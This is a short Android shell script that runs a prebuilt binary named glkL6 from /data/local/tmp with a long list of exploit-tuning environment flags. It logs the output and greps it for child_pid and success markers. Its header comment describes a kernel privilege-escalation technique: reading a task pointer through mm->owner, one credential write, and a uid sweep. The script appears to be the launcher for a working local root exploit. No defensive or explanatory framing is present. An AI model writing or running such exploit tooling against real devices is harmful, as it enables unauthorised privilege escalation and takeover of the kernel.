#!/system/bin/sh
# L5 via mm->owner: 2 reads (exact task pointer) + 1 cred write + free uid sweep.
#   $1 = tag
cd /data/local/tmp || exit 1
TAG=${1:-m1}
LOG=/data/local/tmp/mm_$TAG.log
echo "tag=$TAG boot_id=$(cat /proc/sys/kernel/random/boot_id)"
env GLK_L5=1 GLK_L5_MM=1 GLK_SIGKICK=1 GLK_SHIFT=4 \
    GLK_CLEAN=1 GLK_OWNER_ZERO=1 GLK_RELEASE_PIPE=1 GLK_FAKE_TOP=1 \
    GLK_ONE_CALL=1 GLK_NO_FALLBACK=1 GLK_TASK_OWNER=1 GLK_ONE_SHOT=1 \
    GLK_ARM_CHILD=1 \
    timeout 500 ./glkL6 --load-prebuilt-profile ./profile.bin > "$LOG" 2>&1
echo "rc=$?"
grep -E 'child_pid|L5 mm|success=' "$LOG" | tail -12
